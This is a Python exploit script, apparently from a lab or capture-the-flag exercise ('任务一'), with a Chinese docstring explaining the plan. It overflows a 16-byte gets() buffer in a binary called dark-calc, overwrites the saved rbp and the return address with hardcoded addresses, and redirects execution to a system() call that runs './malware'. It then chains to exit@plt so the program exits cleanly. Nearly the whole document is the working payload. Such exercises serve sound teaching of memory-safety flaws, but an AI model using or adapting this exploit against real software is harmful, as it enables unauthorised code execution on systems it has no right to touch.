#!/usr/bin/env python3
"""任务一：利用栈溢出劫持 input() 的返回地址，在 dark-calc 中执行 ./malware。

dark-calc 的 input() 把 gets() 读到的内容放在 [rbp-0x10]，缓冲区 16 字节，
保存的 rbp 8 字节，所以返回地址在缓冲区起点 +0x18 = 24 字节处。

    偏移 0x00  expression[16]      <- gets() 写入
    偏移 0x10  saved rbp           <- 我们改成"返回地址槽"的地址
    偏移 0x18  return address      <- 我们改成 0x401a6b

攻击思路：
  1. 缓冲区开头放 "./malware\0"，input() 里的 strcpy 会把它复制到全局
     command_buf(0x6030d0)；
  2. 用 24 字节填满 expression + saved rbp，覆盖返回地址；
  3. 返回地址改成 eval() 里 "mov edi, command_buf; call system" 那一条指令
     (0x401a6b)，于是 system() 直接执行 command_buf 里的 "./malware"，
     跳过了 eval 拼接 "echo $((" 的过程；
  4. 顺手把 eval 返回时的落点安排成 exit@plt，程序干净退出（不崩溃）。
"""
import struct
import sys


def p64(value):
    return struct.pack("<Q", value)


CMD_BUF = 0x6030D0          # 全局变量 command_buf
SYSTEM_CALL = 0x401A6B      # eval+0x94: mov edi, 0x6030D0 ; call system@plt
EXIT_PLT = 0x401880         # exit@plt
RET_SLOT = 0x721000800FE8   # input 的返回地址槽（[rbp+8]），栈是固定的

payload = b"./malware\x00"          # command_buf 的内容
payload += b"A" * 6                 # 填满 expression 剩下的 6 字节
payload += p64(RET_SLOT)            # saved rbp -> 指向返回地址槽
payload += p64(SYSTEM_CALL)         # 覆盖返回地址
payload += p64(EXIT_PLT)            # eval 返回后跳去 exit
payload += b"\n"                     # 让 gets() 知道输入结束

sys.stdout.buffer.write(payload)
